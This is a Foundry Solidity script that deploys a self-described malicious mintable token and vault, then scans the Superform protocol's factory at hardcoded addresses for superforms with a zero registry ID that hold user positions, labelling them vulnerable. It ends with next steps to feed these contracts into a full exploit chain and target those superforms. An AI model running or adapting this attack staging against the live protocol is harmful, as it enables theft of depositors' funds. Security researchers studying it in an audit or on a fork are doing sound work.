// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperformFactory {
    function getSuperformCount() external view returns (uint256);
    function superforms(uint256 index) external view returns (uint256);
    function isSuperform(uint256 superformId) external view returns (bool);
    function getSuperform(uint256 superformId) external view returns (address, uint32, uint64);
    function createSuperform(uint32 formImplementationId_, address vault_) external returns (uint256 superformId_, address superform_);
}

interface IBaseForm {
    function getStateRegistryId() external view returns (uint8);
    function asset() external view returns (address);
}

interface ISuperPositions {
    function totalSupply(uint256 id) external view returns (uint256);
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IERC20 {
    function balanceOf(address account) external view returns (uint256);
    function symbol() external view returns (string memory);
}

/**
 * @title MaliciousToken
 * @notice ERC20 token that mints tokens to owner on demand
 */
contract MaliciousToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    
    string public name = "Malicious Token";
    string public symbol = "MAL";
    uint8 public decimals = 18;
    
    address public owner;
    
    constructor() {
        owner = msg.sender;
    }
    
    function mint(address to, uint256 amount) external {
        require(msg.sender == owner, "Not owner");
        balanceOf[to] += amount;
        emit Transfer(address(0), to, amount);
    }
    
    function transfer(address to, uint256 amount) external returns (bool) {
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        emit Transfer(msg.sender, to, amount);
        return true;
    }
    
    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "Insufficient balance");
        require(allowance[from][msg.sender] >= amount, "Insufficient allowance");
        
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        
        emit Transfer(from, to, amount);
        return true;
    }
    
    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        emit Approval(msg.sender, spender, amount);
        return true;
    }
    
    event Transfer(address indexed from, address indexed to, uint256 value);
    event Approval(address indexed owner, address indexed spender, uint256 value);
}

/**
 * @title MaliciousVault
 * @notice Simple ERC4626-like vault
 */
contract MaliciousVault {
    MaliciousToken public asset;
    mapping(address => uint256) public balanceOf;
    uint256 public totalSupply;
    
    constructor(address _asset) {
        asset = MaliciousToken(_asset);
    }
    
    function deposit(uint256 assets, address receiver) external returns (uint256 shares) {
        asset.transferFrom(msg.sender, address(this), assets);
        shares = assets;
        balanceOf[receiver] += shares;
        totalSupply += shares;
        return shares;
    }
    
    function withdraw(uint256 amount, address receiver) external returns (uint256) {
        require(balanceOf[msg.sender] >= amount, "Insufficient balance");
        balanceOf[msg.sender] -= amount;
        totalSupply -= amount;
        asset.transfer(receiver, amount);
        return amount;
    }
    
    function redeem(uint256 shares, address receiver, address) external returns (uint256) {
        require(balanceOf[msg.sender] >= shares, "Insufficient balance");
        balanceOf[msg.sender] -= shares;
        totalSupply -= shares;
        asset.transfer(receiver, shares);
        return shares;
    }
    
    function convertToShares(uint256 assets) external pure returns (uint256) {
        return assets;
    }
    
    function convertToAssets(uint256 shares) external pure returns (uint256) {
        return shares;
    }
    
    function totalAssets() external view returns (uint256) {
        return asset.balanceOf(address(this));
    }
}

/**
 * @title DeployAndQuerySuperforms
 * @notice Deploy contracts and query all superform IDs
 */
contract DeployAndQuerySuperforms is Script {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant FACTORY = 0xD85ec15A9F814D6173bF1a89273bFB3964aAdaEC;
    
    function run() external {
        vm.startBroadcast();
        
        address origin = msg.sender;
        console.log("=== DEPLOY AND QUERY SUPERFORMS ===");
        console.log("Origin Address:", origin);
        console.log("Using Tenderly RPC");
        
        // Step 1: Deploy malicious token
        console.log("\n[1/3] Deploying Malicious Token...");
        MaliciousToken token = new MaliciousToken();
        console.log("Token deployed at:", address(token));
        
        // Step 2: Deploy malicious vault
        console.log("\n[2/3] Deploying Malicious Vault...");
        MaliciousVault vault = new MaliciousVault(address(token));
        console.log("Vault deployed at:", address(vault));
        
        // Step 3: Query all superform IDs
        console.log("\n[3/3] Querying All Superform IDs...");
        ISuperformFactory factory = ISuperformFactory(FACTORY);
        
        uint256 count = factory.getSuperformCount();
        console.log("Total superforms found:", count);
        
        bytes32 positionsKey = keccak256("SUPER_POSITIONS");
        address superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(positionsKey);
        
        console.log("\n=== SUPERFORM ANALYSIS ===");
        
        uint256 vulnerableCount = 0;
        uint256 withHoldersCount = 0;
        uint256 id0Count = 0;
        uint256 checked = 0;
        
        // Check all superforms (or first 40 to avoid errors)
        uint256 maxCheck = count < 40 ? count : 40;
        console.log("Checking first", maxCheck, "superforms...\n");
        
        for (uint256 i = 0; i < maxCheck; i++) {
            unchecked {
                checked = i + 1;
            }
            try factory.superforms(i) returns (uint256 superformId) {
                try factory.getSuperform(superformId) returns (address superform, uint32 formImplId, uint64 chainId) {
                    uint256 formBeaconId = superformId >> 224;
                    
                    uint8 formRegistryId = 255;
                    bool hasRegistryId = false;
                    try IBaseForm(superform).getStateRegistryId() returns (uint8 regId) {
                        formRegistryId = regId;
                        hasRegistryId = true;
                    } catch {}
                    
                    uint256 supply = 0;
                    try ISuperPositions(superPositions).totalSupply(superformId) returns (uint256 s) {
                        supply = s;
                    } catch {}
                    
                    address assetAddr = address(0);
                    string memory assetSymbol = "N/A";
                    try IBaseForm(superform).asset() returns (address a) {
                        assetAddr = a;
                        try IERC20(a).symbol() returns (string memory sym) {
                            assetSymbol = sym;
                        } catch {}
                    } catch {}
                    
                    // Log details
                    console.log("\n--- Superform", i, "---");
                    console.log("SuperformId:", superformId);
                    console.log("Superform Address:", superform);
                    console.log("Form Implementation ID:", formImplId);
                    console.log("Form Beacon ID:", formBeaconId);
                    if (hasRegistryId) {
                        console.log("Form Registry ID:", formRegistryId);
                    } else {
                        console.log("Form Registry ID: N/A");
                    }
                    console.log("Chain ID:", chainId);
                    console.log("Total Supply:", supply);
                    console.log("Asset:", assetAddr);
                    console.log("Asset Symbol:", assetSymbol);
                    
                    // Check for vulnerabilities
                    if (formBeaconId == 0) {
                        id0Count++;
                        console.log("*** FORM BEACON ID = 0 ***");
                    }
                    
                    if (hasRegistryId && formRegistryId == 0) {
                        vulnerableCount++;
                        console.log("*** VULNERABLE: formRegistryId = 0 ***");
                    }
                    
                    if (supply > 0) {
                        withHoldersCount++;
                        console.log("*** HAS HOLDERS ***");
                    }
                } catch {
                    console.log("\n--- Superform", i, "---");
                    console.log("ERROR: Failed to get superform details");
                }
            } catch {
                console.log("\n--- Superform", i, "---");
                console.log("ERROR: Failed to get superform ID");
            }
        }
        
        // Summary (always print even if loop failed)
        console.log("\n=== SUMMARY ===");
        console.log("Total superforms in factory:", count);
        console.log("Superforms checked:", checked);
        console.log("Superforms with formBeaconId = 0:", id0Count);
        console.log("Superforms with formRegistryId = 0:", vulnerableCount);
        console.log("Superforms with holders:", withHoldersCount);
        
        console.log("\n=== DEPLOYED CONTRACTS ===");
        console.log("Malicious Token:", address(token));
        console.log("Malicious Vault:", address(vault));
        console.log("Origin Address:", origin);
        
        console.log("\n=== NEXT STEPS ===");
        console.log("1. Use deployed contracts in FullExploitChain.s.sol");
        console.log("2. Target vulnerable superforms (formRegistryId = 0)");
        console.log("3. Or use our minter superform to get initial SuperPositions");
        
        vm.stopBroadcast();
    }
}






